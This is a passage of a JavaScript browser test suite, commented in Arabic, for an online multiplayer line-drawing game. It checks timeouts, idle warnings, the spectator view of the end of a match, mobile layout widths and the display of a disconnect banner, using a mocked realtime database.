  } finally { if (C) await C.close(); await W.close(); }
});

// v42.1 (فحصك 2026-12-30): السجل خارج الغرفة (3.8أ)، فخبر "انتهت" قد يسبق آخر خط — عند المشاهد كانت تظهر "انتهت المباراة" بلا فائز
scenario('online-duo-end-before-last-line', async () => {
  const r = suite('v42.1 متصفح: خبر النهاية يصل قبل آخر خط — المشاهد والخصم يريان نافذة النتيجة بالفائز وحدها، واللوحة كاملة');
  const W = await duoPages(browser);
  const { pa, pb, room, code, rtdb } = W;
  let C = null; const send0 = rtdb.send;
  try {
    C = await makeContext(browser, { uid: 'userC', shared: rtdb });
    const pc = await C.context.newPage();
    await guestLogin(pc, C.log);
    await pc.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pc.waitForSelector('#room-code-input', { state: 'visible', timeout: 8000 });
    pc.once('dialog', d => d.accept().catch(() => {}));
    await pc.fill('#player-name-input', 'كريم'); await pc.fill('#room-code-input', code); await pc.click('#join-room-btn');
    await pc.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    await sleep(2000);
    // أداة يشتريها صاحب الدور ولا يستعملها: تُكشف للمشاهد في النهاية بشكلها عند صاحبها
    const X = Number(room().clock.currentPlayer), px = X === 1 ? pa : pb;
    rtdb.root.users[X === 1 ? 'userA' : 'userB'].coins = 40; rtdb.notify?.();
    await px.evaluate(() => document.querySelectorAll('#inventory-bar .shop-btn')[1]?.click()); await sleep(900);
    const slot = (p, sel) => p.evaluate((sel) => [...document.querySelectorAll(sel)].map(e => e.innerHTML.replace(/\s+/g, ' ')).join('|'), sel);
    const mine = await slot(px, '#inventory-bar .inv-slot.filled');
    // قيود السجل تصل بعد أخبار الغرفة بـ600ms (قناتان: لا ترتيب مضموناً بينهما)
    rtdb.send = function (conn, msg, ms) { const b = msg && msg.d && msg.d.a === 'd' && msg.d.b; return send0.call(this, conn, msg, b && /^\/log\//.test(b.p) ? 600 : ms); };
    let ok = true;
    for (let i = 0; i < LINES3.length && room().status === 'playing' && ok; i++) { ok = await playOne(room, { 1: pa, 2: pb }); await sleep(800); }
    r.ok(room().status === 'finished' && room().result?.reason === 'natural', `انتهت طبيعياً: ${JSON.stringify({ st: room().status, res: room().result })}`);
    await sleep(6000);
    const total = LINES3.length;
    const look = (p) => p.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); const { state } = await import('/jazma/js/core/state.js?v=' + v);
      return { alerts: [...document.querySelectorAll('.end-alert')].map(e => e.textContent.slice(0, 80)), win: !document.getElementById('winner-screen')?.classList.contains('hidden'),
        msg: document.getElementById('winner-message')?.textContent || '', lines: state.lines.size ?? state.lines.length }; });
    const seen = await slot(pc, '#inventory-bar .inv-slot.spectator');
    const own = [await slot(pa, '#inventory-bar .inv-slot.filled'), await slot(pb, '#inventory-bar .inv-slot.filled')].filter(Boolean).join('|');
    r.ok(/<svg/.test(mine) && seen.split('|').includes(mine) && seen === own, `أدوات اللاعبين عند المشاهد بالرسم والعدد نفسهما (${own.length} ≟ ${seen.length})`);
    if (process.env.JAZAM_SHOTS) for (const [n, p] of [['spec', pc], ['p', px]]) { await p.evaluate(() => { const w = document.getElementById('winner-screen'); w.style.visibility = 'hidden'; document.querySelector('#inventory-bar').scrollIntoView(); }); await sleep(200); await (await p.$('#inventory-bar')).screenshot({ path: process.env.JAZAM_SHOTS + '/bar-' + n + '.png' }); await p.evaluate(() => { document.getElementById('winner-screen').style.visibility = ''; }); }
    if (process.env.JAZAM_SHOTS) await shot(pc, 'spectator-end.png');
    for (const [n, p] of [['المشاهد', pc], ['اللاعب 1', pa], ['اللاعب 2', pb]]) {
      const s = await look(p);
      r.ok(s.win && s.alerts.length === 0 && /فاز|فزت|تعادل|خسرت/.test(s.msg) && s.lines === total, `${n}: نافذة النتيجة وحدها واللوحة كاملة ${JSON.stringify(s)}`);
    }
    await settleNoViolations(r, pc, C.log, 'كريم (المشاهد)');
  } finally { rtdb.send = send0; if (C) await C.close(); await W.close(); }
});

scenario('online-duo-timeout', async () => {
  const r = suite('3.6أ متصفح: نفد بنك صاحب الدور — main.js يطلب "نفد الوقت" من الخادم فتُكتب النتيجة وتظهر عند الصفحتين');
  const W = await duoPages(browser);
  const { pa, pb, room, rtdb, code } = W;
  try {
    const cp = Number(room().clock?.currentPlayer || 1);
    r.ok(typeof room().clock?.startedAt === 'number', 'بدأت المباراة وساعتها');
    rtdb.delay = 90;   // شبكة حقيقية (ذهاباً وإياباً ~180ms): يكشف كتابتين متزامنتين للنتيجة (v41.1)
    rtdb.setAt(`rooms/${code}/clock/banks/${cp}`, 2); rtdb.broadcast(`rooms/${code}/clock/banks/${cp}`);   // بنك صاحب الدور ثانيتان
    // نفد وقته ولم تُكتب النتيجة بعد: خطّ متأخر منه لا يُرسم ولا يُرسل (كان ينقل الدور فتستمر المباراة وبنكه صفر)
    { const c0 = room().clock, late = cp === 1 ? pa : pb, before = Object.keys(room().moves || {}).length;
      while (Date.now() < Number(c0.turnStartAt) + 2000 + 250) await sleep(20);
      const open = !room().result; await clickLine(late, LINES3[0]); await sleep(250); await clickLine(late, LINES3[4]);
      const drawn = await late.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); return (await import('/jazma/js/core/state.js?v=' + v)).state.lines.size; });
      r.ok(open && drawn === 0 && Object.keys(room().moves || {}).length === before, `بعد نفاد الوقت وقبل النتيجة: لا خط (النتيجة لم تُكتب بعد: ${open}، مرسوم ${drawn})`); }
    let res = null;
    for (let i = 0; i < 100 && !(res = room().result); i++) await sleep(150);
    r.ok(res && res.reason === 'timeout' && res.loser === cp && room().status === 'finished', `نتيجة "نفد الوقت" من الخادم: ${JSON.stringify(res)}`);
    const shownEnd = async (p) => p.evaluate(() => !document.getElementById('winner-screen').classList.contains('hidden'));
    for (let i = 0; i < 40 && !(await shownEnd(pa) && await shownEnd(pb)); i++) await sleep(200);
    const twice = (rtdb.denied || []).filter(d => /"reason":"timeout"/.test(String(d.d)));
    r.ok(twice.length === 0, `النتيجة تكتبها صفحة واحدة — لا رفض في الـconsole (${twice.map(d => d.uid)})`);
    const ended = async (p) => p.evaluate(() => { const w = document.getElementById('winner-screen'); return !!w && !w.classList.contains('hidden'); });
    r.ok(await ended(pa) && await ended(pb), 'الصفحتان أظهرتا النهاية');
  } finally { await W.close(); }
});

// ── v41.0 (3.7): الوقوف بلا لعب — التحذير على الشاشة فعلاً (مرئي، ولا يحجب النقر)، يختفي بأي خط (ولو بقي الدور لي)، ومن نفد
// وقته واقفاً تضيع جواهره وتقول النافذة لماذا، والفائز خبرته بقدر ما لُعب ──
scenario('online-duo-idle', async () => {
  const r = suite('3.7 متصفح: الوقوف بلا لعب — تحذير ظاهر قبل 30 ثانية يختفي عند اللعب، ثم نفاد الوقت: جواهر الواقف تضيع، وخبرة الفائز بقدر ما لُعب');
  const W = await duoPages(browser, '', { deviceA: devices['iPhone 13'] });
  const { pa, pb, room, rtdb, code } = W, pages = { 1: pa, 2: pb };
  const setBank = (seat, sec) => { rtdb.setAt(`rooms/${code}/clock/banks/${seat}`, sec); rtdb.broadcast(`rooms/${code}/clock/banks/${seat}`); };
  const setCoins = (p, n) => p.evaluate(async (n) => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v');
    const w = await import('/jazma/js/core/wallet.js?v=' + v); w.resetMatchCoins(); w.addMatchCoins(n); }, n);
  const warn = p => p.evaluate(() => { const e = document.getElementById('idle-warn'); if (!e) return null; const b = e.getBoundingClientRect(), cs = getComputedStyle(e);
    const top = document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2);
    return { text: e.textContent, pos: cs.position, vis: cs.visibility !== 'hidden' && cs.display !== 'none' && Number(cs.opacity) > 0.5, inView: b.y >= 0 && b.bottom <= innerHeight && b.x >= 0 && b.right <= innerWidth && b.height > 20, blocks: !!top && e.contains(top), box: [b.x, b.y, b.right, b.bottom, innerWidth, innerHeight, document.documentElement.clientWidth, document.documentElement.scrollWidth].map(Math.round).join() }; });
  const rows = p => p.evaluate(() => ({ medals: [...document.querySelectorAll('#winner-details > div')].map(d => getComputedStyle(d, '::before').content.replace(/["\s]/g, '')).join(), xp: document.querySelector('#winner-screen .xp-row')?.textContent || '', lost: document.querySelector('#winner-screen .lost-row')?.textContent || '', win: !document.getElementById('winner-screen').classList.contains('hidden') }));
  try {
    for (let i = 0; i < 3; i++) if (!await playOne(room, pages)) { r.ok(false, `الحركة ${i + 1} لم تصل`); return; }
    await sleep(500);
    { // الأدوات: نقرٌ على المتجر بلا رصيد ليس فعلاً؛ شراءٌ تمّ أو سمكة استُعملت: فعل
      const X = Number(room().clock.currentPlayer), px = pages[X], uid = X === 1 ? 'userA' : 'userB';
      const wallet = n => { rtdb.setAt(`users/${uid}/coins`, n); rtdb.broadcast(`users/${uid}/coins`); };
      const buy = () => px.evaluate(() => { const b = document.querySelectorAll('.shop-btn')[0]; b.click(); return b.textContent; });
      await setCoins(px, 7); setBank(X, 28); await sleep(900);
      r.ok(await warn(px) !== null, 'واقفٌ ووقته 28 ثانية: التحذير');
      wallet(0); await sleep(300); const label = await buy(); await sleep(900);
      r.ok(await warn(px) !== null, `نقر المتجر بلا رصيد (${label}): التحذير باقٍ`);
      wallet(20); await sleep(300); await buy(); await sleep(1200);
      r.ok(await warn(px) === null && rtdb.root.users[uid].coins === 15, `شراءٌ تمّ (${rtdb.root.users[uid].coins}): التحذير اختفى`);
      setBank(X, 200); await sleep(300);
      const Y = X === 1 ? 2 : 1, py = pages[Y];   // سمكة في مخزون الآخر قبل دوره
      await py.evaluate(async (Y) => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); (await import('/jazma/js/core/powers.js?v=' + v)).addPower(Y, 'water'); }, Y);
      if (!await playOne(room, pages)) { r.ok(false, 'حركة صاحب الأداة لم تصل'); return; }
      await sleep(500); await setCoins(py, 7); setBank(Y, 28); await sleep(900);
      r.ok(Number(room().clock.currentPlayer) === Y && await warn(py) !== null, 'الآخر واقف ووقته 28 ثانية: التحذير');
      await py.evaluate(() => { document.querySelectorAll('.power-tut-overlay .ptc-btn').forEach(b => b.click()); document.querySelector('#inventory-bar .inv-slot.filled:not(.disabled)')?.click(); });
      await sleep(900);
      r.ok(await warn(py) === null, 'سمكة استُعملت: التحذير اختفى');
      setBank(Y, 200); await sleep(300);
    }
    if (!await playOne(room, pages)) { r.ok(false, 'الحركة 5 لم تصل'); return; }
    await sleep(500);
    const S = Number(room().clock.currentPlayer), O = S === 1 ? 2 : 1;
    await setCoins(pages[S], 7); await setCoins(pages[O], 7);
    setBank(S, 200); await sleep(700);
    r.ok(await warn(pages[S]) === null, 'لا تحذير والوقت طويل');
    setBank(S, 28); await sleep(1500);
    const w1 = await warn(pages[S]);
    await shot(pages[S], 'idle.png');
    r.ok(w1 && /^⚠️ العب خلال 0:\d\d — نفاد وقتك بلا حركة يُحسب انسحاباً وتضيع 7 عملة$/.test(w1.text) && w1.pos === 'fixed' && w1.vis && w1.inView, `التحذير ظاهر على الشاشة: ${JSON.stringify(w1)}`);
    r.ok(w1 && !w1.blocks, 'التحذير لا يحجب النقر على ما تحته');
    r.ok(await warn(pages[O]) === null, 'المنتظر لا يرى تحذيراً (ليس دوره)');
    r.ok(await playOne(room, pages) && Number(room().clock.currentPlayer) === S, 'خط أكمل مربعاً: الدور بقي لصاحبه');
    await sleep(900);
    r.ok(await warn(pages[S]) === null, 'لعبتُ (والدور ما زال لي ووقتي قليل): التحذير اختفى ولم يعد');
    setBank(S, 200); await sleep(400);
    r.ok(await playOne(room, pages) && Number(room().clock.currentPlayer) === O, 'خط لا يكمل مربعاً: الدور للآخر');
    await sleep(500);
    await setCoins(pages[O], 7); setBank(O, 4);
    let res = null; for (let i = 0; i < 100 && !(res = room().result); i++) await sleep(150);
    await sleep(1800);
    r.ok(res && res.reason === 'timeout' && res.loser === O, `نفد وقت الواقف: ${JSON.stringify(res)}`);
    for (let i = 0; i < 40 && !((await rows(pages[O])).win && (await rows(pages[S])).win); i++) await sleep(200);
    await sleep(500);
    const lo = await rows(pages[O]), wi = await rows(pages[S]);
    r.ok(lo.win && /^💎 ضاعت 7 عملة من جواهر هذه المباراة — الوقوف بلا لعب/.test(lo.lost) && lo.xp === '', `نافذة الواقف تقول ما ضاع ولماذا: ${JSON.stringify(lo)}`);
    r.ok(wi.win && wi.xp === '⭐ +15 خبرة (لُعب 58% من اللوحة)' && wi.lost === '', `نافذة الفائز: خبرته بقدر ما لُعب (7 من 12 خطاً): ${JSON.stringify(wi)}`);
    r.ok(await warn(pages[O]) === null, 'لا تحذير بعد النهاية');
    r.ok(lo.medals === '🥇,🥈,none' && /^🥇,🥈(,none)+$/.test(wi.medals), `الميداليات للاعبين وحدهم، لا لسطور الخبرة والجواهر (${lo.medals} | ${wi.medals})`);
    for (const [n, p] of [['loser', pages[O]], ['winner', pages[S]]]) await shot(p, `${n}.png`);
    await settleNoViolations(r, pa, W.A.log, 'أحمد'); await settleNoViolations(r, pb, W.B.log, 'باسل');
  } finally { await W.close(); }
});

// ── v41.0: الصفحة لا تنزاح أفقياً على الجوال أثناء المباراة (شريط الأدوات كان أعرض من الشاشة بنحو 70px) ──
scenario('online-duo-phone-width', async () => {
  const r = suite('v41.0 متصفح: لا شيء يخرج عن عرض الجوال أثناء المباراة (390 و360) — شريط الأدوات بزرّي المتجر والدليل');
  const W = await duoPages(browser, '', { deviceA: devices['iPhone 13'] });
  try {
    await W.pb.setViewportSize({ width: 360, height: 640 }); await sleep(500);
    for (const [n, p] of [['390', W.pa], ['360', W.pb]]) {
      const st = await p.evaluate(() => { const w = document.documentElement.clientWidth, bar = document.getElementById('inventory-bar');
        return { w, sw: document.documentElement.scrollWidth, kids: bar.children.length, shop: bar.querySelectorAll('.shop-btn').length,
          over: [...document.querySelectorAll('#app, #inventory-bar, #inventory-bar > *')].filter(e => { const b = e.getBoundingClientRect(); return b.width > 0 && (b.right > w + 1 || b.left < -1); }).map(e => e.id || e.className),
          small: [...bar.querySelectorAll('.inv-slot, .shop-btn, .guide-btn')].filter(e => e.getBoundingClientRect().width < 30).length }; });
      await shot(p, `w${n}.png`);
      r.ok(st.sw <= st.w && st.over.length === 0 && st.shop === 2 && st.small === 0, `عرض ${n}: ${JSON.stringify(st)}`);
    }
  } finally { await W.close(); }
});

// ── v41.1 (فحصك 2026-12-28): حساب مسجَّل على الجوال — شريطه كان 442px فيوسّع الصفحة الرئيسية كلها ويُقصّ العنوان. (فحوص العرض قبله
// كانت بضيف، وشريط الضيف أقصر) ──
scenario('phone-width-registered', async () => {
  const r = suite('v41.1 متصفح: حساب مسجَّل على الجوال (430 إلى 320) — الصفحة لا تنزاح أفقياً، والعنوان والأزرار كاملة، في الرئيسية والمباراة');
  const { context, log, close } = await makeContext(browser, { device: devices['iPhone 13'], registered: 'محمد عبد الرحمن الطويل' });
  const p = await context.newPage();
  const look = () => p.evaluate(() => { const w = document.documentElement.clientWidth;
    const out = [...document.querySelectorAll('body *')].filter(e => { const b = e.getBoundingClientRect(), cs = getComputedStyle(e); return b.width > 0 && b.height > 0 && cs.visibility !== 'hidden' && b.left > -900 && (b.right > w + 1 || b.left < -1); }).map(e => e.id || e.className || e.tagName);
    return { w, sw: document.documentElement.scrollWidth, out: out.slice(0, 5), bar: !!document.getElementById('user-bar')?.getBoundingClientRect().width }; });
  try {
    await guestLogin(p, log);
    await p.evaluate(() => { document.getElementById('coins-count').textContent = '12450'; document.getElementById('xp-level-label').textContent = '🔥 محترف متقدّم'; });
    const guest = await p.evaluate(() => !document.getElementById('guest-upgrade-banner')?.classList.contains('hidden') && document.getElementById('guest-upgrade-banner')?.getBoundingClientRect().width > 0);
    const seen = {};
    for (const vw of [430, 412, 390, 375, 360, 320]) { await p.setViewportSize({ width: vw, height: 740 }); await sleep(250); seen[vw] = await look(); if (vw === 390) await shot(p, 'home390.png'); }
    r.ok(!guest && Object.values(seen).every(x => x.bar && x.sw <= x.w && x.out.length === 0), `الرئيسية: ${JSON.stringify(seen)}`);
    await p.setViewportSize({ width: 360, height: 740 }); await sleep(200);
    r.ok(await p.evaluate(() => ['friends-btn', 'messages-btn', 'nav-menu-toggle', 'xp-info-btn', 'coins-badge'].every(id => { const e = document.getElementById(id), b = e.getBoundingClientRect(), t = document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2); return b.width > 0 && !!t && (t === e || e.contains(t)); })), 'أزرار الشريط كلها ظاهرة وقابلة للنقر على 360');
    await p.click('#start-game'); await p.waitForSelector('canvas', { state: 'visible', timeout: 15000 }); await sleep(600);
    const game = {}; for (const vw of [430, 390, 360, 320]) { await p.setViewportSize({ width: vw, height: 740 }); await sleep(400); game[vw] = await look(); if (vw === 360) await shot(p, 'game360.png'); }
    r.ok(Object.values(game).every(x => x.sw <= x.w && x.out.length === 0), `المباراة: ${JSON.stringify(game)}`);
    await settleNoViolations(r, p, log, 'المسجَّل');
  } finally { await close(); }
});

// ── v41.0: دليل اللعبة على الجوال — تبويب القواعد مقروء كاملاً (يُمرَّر، ولا يخرج نصّ عن الشاشة)، ومن دليل الخبرة إليه ──
scenario('guide-rules-mobile', async () => {
  const r = suite('v41.0 متصفح: شرح القواعد داخل اللعبة على الجوال — دليل الخبرة ثم "كل قواعد المباراة"، والتبويبان، والتمرير لآخر قاعدة');
  const { context, log, close } = await makeContext(browser, { device: devices['iPhone 13'] });
  const page = await context.newPage();
  try {
    await guestLogin(page, log);
    await page.click('#xp-info-btn'); await sleep(500);
    await shot(page, 'xpguide.png');
    await page.evaluate(() => document.getElementById('xpg-rules-btn').scrollIntoView({ block: 'center' }));
    await page.click('#xpg-rules-btn'); await sleep(700);
    await shot(page, 'rules.png');
    const st = await page.evaluate(() => { const g = document.getElementById('guide-rules'), cards = [...g.querySelectorAll('.guide-card')], last = cards[cards.length - 1]; last.scrollIntoView({ block: 'end' });
      const b = last.getBoundingClientRect(), t = document.elementFromPoint(b.x + b.width / 2, Math.min(b.bottom, innerHeight) - 8);
      return { n: cards.length, tools: getComputedStyle(document.getElementById('guide-tools')).display, over: cards.filter(c => c.scrollWidth > c.clientWidth + 1 || c.getBoundingClientRect().right > innerWidth + 1 || c.getBoundingClientRect().left < -1).length, lastSeen: b.bottom <= innerHeight + 1 && b.top >= 0 && !!t && last.contains(t) }; });
    await sleep(200); await shot(page, 'rules_end.png');
    r.ok(st.n === 9 && st.tools === 'none' && st.over === 0 && st.lastSeen, `القواعد مقروءة كاملة: ${JSON.stringify(st)}`);
    await page.click('#guide-tab-tools'); await sleep(200);
    const t2 = await page.evaluate(() => ({ rules: getComputedStyle(document.getElementById('guide-rules')).display, tools: getComputedStyle(document.getElementById('guide-tools')).display }));
    r.ok(t2.rules === 'none' && t2.tools !== 'none', `تبويب الأدوات: ${JSON.stringify(t2)}`);
    await shot(page, 'tools.png');
    await settleNoViolations(r, page, log, 'الدليل');
  } finally { await close(); }
});

// ── 3.6أ (فحصك 2026-12-12: الشريط لم يظهر عند الحاضر، وظهرت النتيجة بالغياب): الخصم يغلق صفحته — شريط "بانتظار عودته"
// ظاهر فعلاً على الشاشة (موجود، مرئي، فوق اللوحة، بنصّه وعدّاده) — المحاكي يقرأ نصّه فقط ولا يرى الشاشة ──
scenario('online-duo-away-banner', async () => {
  // المنتظر المضيف (أحمد، شاشة حاسوب) والمنضمّ (باسل، شاشة جوال) — كلٌّ يرى الشريط حين يغلق الآخر صفحته
  for (const watcher of ['المضيف', 'المنضمّ']) {
    const r = suite(`3.6أ متصفح: الخصم يغلق صفحته — شريط "⏳ … بانتظار عودته" ظاهر على شاشة ${watcher} بعدّاده`);
    const W = await duoPages(browser, '', { deviceA: { viewport: { width: 1366, height: 768 } } });
    const { pa, pb, room } = W;
    const host = watcher === 'المضيف', see = host ? pa : pb, gone = host ? pb : pa, goneSeat = host ? 2 : 1, goneName = host ? 'باسل' : 'أحمد';
    try {
      for (let i = 0; i < 60 && !(room().clock && Date.now() - room().clock.startedAt > 10000); i++) await sleep(250);
      await gone.close();
      let away = null;
      for (let i = 0; i < 80 && away == null; i++) { await sleep(250); away = room().away && room().away[goneSeat]; }
      r.ok(typeof away === 'number', `غياب ${goneName} كُتب في الغرفة (${away})`);
      await sleep(1500);
      const st = await see.evaluate(() => {
        const el = document.getElementById('away-banner');
        if (!el) return { exists: false };
        const cs = getComputedStyle(el), b = el.getBoundingClientRect();
        const top = document.elementFromPoint(b.x + b.width / 2, b.y + b.height / 2);
        return { exists: true, text: el.textContent, display: cs.display, vis: cs.visibility, op: cs.opacity, pos: cs.position, h: b.height, y: b.y,
          inView: b.y >= 0 && b.bottom <= innerHeight, onTop: !!top && (top === el || el.contains(top)), topEl: top && (top.id || top.className || top.tagName) };
      });
      if (host) await see.screenshot({ path: '/tmp/claude-0/-home-claude/bc9b0d3a-c72e-5e92-a60e-04665bbf71c7/scratchpad/away_banner.png' }).catch(() => {});
      r.ok(st.exists && new RegExp(`${goneName} انقطع — بانتظار عودته \\d:\\d\\d`).test(st.text || ''), `الشريط بنصّه: ${JSON.stringify(st)}`);
      r.ok(st.exists && st.pos === 'fixed' && st.display !== 'none' && st.vis !== 'hidden' && Number(st.op) > 0.5 && st.h > 10 && st.inView && st.onTop,
        `الشريط ظاهر أعلى الشاشة فوق كل شيء: ${JSON.stringify(st)}`);
    } finally { await W.close(); }
  }
});

scenario('online-duo-multi-timeout', async () => {
  const r = suite('3.6أ متصفح: جماعي (لاعبان) — نفد بنكي: main.js ينقل الدور ثم يخرجني (timeOutSelfMulti — تخطٍّ وبنك صفر في كتابة، ثم الخروج بعدها)');
  const A = await makeContext(browser, { uid: 'userA' });
  const B = await makeContext(browser, { uid: 'userB', shared: A.rtdb });
  const pa = await A.context.newPage(), pb = await B.context.newPage();
  try {
    await guestLogin(pa, A.log); await spy(pa);
    await pa.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
    await pa.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pa.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
    await pa.fill('#player-name-input', 'أحمد');
    await pa.click('#create-multi-btn');
    await pa.waitForSelector('#multi-count-chips .chip', { state: 'visible', timeout: 8000 });
    await pa.evaluate(() => [...document.querySelectorAll('#multi-count-chips .chip')].find(c => c.textContent.includes('2'))?.click());
    await pa.click('#multi-create-confirm');
    await pa.waitForFunction(() => /^[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(document.getElementById('multi-code-display')?.textContent.trim() || ''), null, { timeout: 12000 });
    const code = (await pa.evaluate(() => document.getElementById('multi-code-display').textContent.trim())).replace('-', '');
    await guestLogin(pb, B.log); await spy(pb);
    await pb.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pb.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
    await pb.fill('#player-name-input', 'باسل');
    await pb.fill('#room-code-input', code);
    await pb.click('#join-room-btn');
    await pa.waitForSelector('#multi-start-btn:not(.hidden)', { state: 'visible', timeout: 12000 });
    await pa.click('#multi-start-btn');
    await pa.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    await pb.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    const rtdb = A.rtdb, room = () => roomWithLog(rtdb, code);
    for (let i = 0; i < 60 && typeof room().clock?.startedAt !== 'number'; i++) await sleep(250);
    const cp = Number(room().clock?.currentPlayer || 1);
    const seatOf = uid => Number(room().players?.[uid]?.num);
    const outUid = seatOf('userA') === cp ? 'userA' : 'userB', page = outUid === 'userA' ? pa : pb, other = cp === 1 ? 2 : 1;
    r.ok(typeof room().clock?.startedAt === 'number' && seatOf('userA') && seatOf('userB'), `بدأت المباراة الجماعية (${JSON.stringify(room().players && Object.values(room().players).map(p => p.num))})`);
    rtdb.setAt(`rooms/${code}/clock/banks/${cp}`, 2); rtdb.broadcast(`rooms/${code}/clock/banks/${cp}`);
    let p = null;
    for (let i = 0; i < 100; i++) { p = room().players?.[outUid]; if (p && p.active === false) break; await sleep(150); }
    await sleep(800);
    const mv = Object.values(room().moves || {}).filter(m => m && m.key === '__skip__' && m.by === cp);
    r.ok(p && p.active === false && p.outReason === 'time', `النافد خرج "نفد وقته" (${JSON.stringify(p && { active: p.active, why: p.outReason })})`);
    r.ok(mv.length === 1 && mv[0].nextTurn === other, `ونقل الدور قبل خروجه بحركة تخطٍّ منه (${JSON.stringify(mv)})`);
    const sp = await spied(page);
    r.ok((sp.timeOutSelfMulti || []).length === 1 && sp.timeOutSelfMulti[0][0] === other && (sp.pushTurnSkip || []).length === 0,
      `main.js: timeOutSelfMulti(${other}) مرة واحدة، لا تخطٍّ منفصل (${JSON.stringify({ t: sp.timeOutSelfMulti, s: sp.pushTurnSkip })})`);
    await settleNoViolations(r, pa, A.log, 'أحمد');
  } finally { await B.close(); await A.close(); }
});

const same2 = (a, b) => JSON.stringify(a) === JSON.stringify(b);
scenario('online-multi3-timeout', async () => {
  const r = suite('3.4 متصفح: جماعي من ثلاثة — نفد وقت الأول: يخرج، والدور ينتقل، والباقيان يُبلَّغان بعد اعتماد خروجه ويكملان اللعب');
  const A = await makeContext(browser, { uid: 'userA' });
  const B = await makeContext(browser, { uid: 'userB', shared: A.rtdb });
  const C = await makeContext(browser, { uid: 'userC', shared: A.rtdb });
  const pa = await A.context.newPage(), pb = await B.context.newPage(), pc = await C.context.newPage();
  try {
    await guestLogin(pa, A.log); await spy(pa);
    await pa.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
    await pa.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pa.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
    await pa.fill('#player-name-input', 'أحمد');
    await pa.click('#create-multi-btn');
    await pa.waitForSelector('#multi-count-chips .chip', { state: 'visible', timeout: 8000 });
    await pa.evaluate(() => [...document.querySelectorAll('#multi-count-chips .chip')].find(c => c.textContent.includes('3'))?.click());
    await pa.click('#multi-create-confirm');
    await pa.waitForFunction(() => /^[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(document.getElementById('multi-code-display')?.textContent.trim() || ''), null, { timeout: 12000 });
    const code = (await pa.evaluate(() => document.getElementById('multi-code-display').textContent.trim())).replace('-', '');
    await guestLogin(pb, B.log); await spy(pb);
    await pb.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pb.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
    await pb.fill('#player-name-input', 'باسل');
    await pb.fill('#room-code-input', code);
    await pb.click('#join-room-btn');
    await guestLogin(pc, C.log); await spy(pc);
    await pc.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
    await pc.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
    await pc.fill('#player-name-input', 'كريم');
    await pc.fill('#room-code-input', code);
    await pc.click('#join-room-btn');
    await pa.waitForSelector('#multi-start-btn:not(.hidden)', { state: 'visible', timeout: 12000 });
    // زر البدء يظهر باثنين: ننتظر الثالث (من ينضم لحظة البدء قد يبقى خارجها — يُسأل "تشاهدها؟")
    for (let i = 0; i < 80 && Object.keys(A.rtdb.root?.rooms?.[code]?.players || {}).length < 3; i++) await sleep(100);
    await sleep(300);
    await pa.click('#multi-start-btn');
    await pa.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    await pb.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    await pc.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
    const rtdb = A.rtdb, room = () => roomWithLog(rtdb, code);
    for (let i = 0; i < 60 && typeof room().clock?.startedAt !== 'number'; i++) await sleep(250);
    const cp = Number(room().clock?.currentPlayer || 1);
    const seatOf = uid => Number(room().players?.[uid]?.num);
    const byUid = { userA: pa, userB: pb, userC: pc }, uidOf = n => Object.keys(byUid).find(u => seatOf(u) === n);
    r.ok([1, 2, 3].every(uidOf) && typeof room().clock?.startedAt === 'number', `بدأت المباراة من ثلاثة (${[1, 2, 3].map(uidOf)})`);
    const outUid = uidOf(cp), rest = [1, 2, 3].filter(n => n !== cp), nextSeat = rest.find(n => n > cp) ?? rest[0];
    // تنبيهات الخروج تختفي بعد ثوانٍ: مراقب يجمعها عند الباقين
    for (const n of rest) await byUid[uidOf(n)].evaluate(() => { window.__toasts = ''; new MutationObserver(ms => ms.forEach(m => m.addedNodes.forEach(x => { window.__toasts += ' | ' + (x.textContent || ''); }))).observe(document.body, { childList: true, subtree: true }); });
    rtdb.setAt(`rooms/${code}/clock/banks/${cp}`, 2); rtdb.broadcast(`rooms/${code}/clock/banks/${cp}`);
    let p = null;
    for (let i = 0; i < 100; i++) { p = room().players?.[outUid]; if (p && p.active === false) break; await sleep(150); }
    await sleep(1200);
    const skips = Object.values(room().moves || {}).filter(m => m && m.key === '__skip__');
    r.ok(p && p.active === false && p.outReason === 'time' && skips.length === 1 && skips[0].by === cp && Number(room().clock.currentPlayer) === nextSeat && room().status === 'playing',
      `خرج "نفد وقته" والدور للمقعد ${nextSeat} والمباراة جارية (${JSON.stringify({ a: p?.active, why: p?.outReason, sk: skips.length, cp: room().clock?.currentPlayer, st: room().status })})`);
    const told = await Promise.all(rest.map(n => byUid[uidOf(n)].evaluate(() => (window.__toasts.match(/نفد وقت/g) || []).length)));
    r.ok(told.every(n => n === 1), `الباقيان أُبلغا مرة واحدة (${told})`);
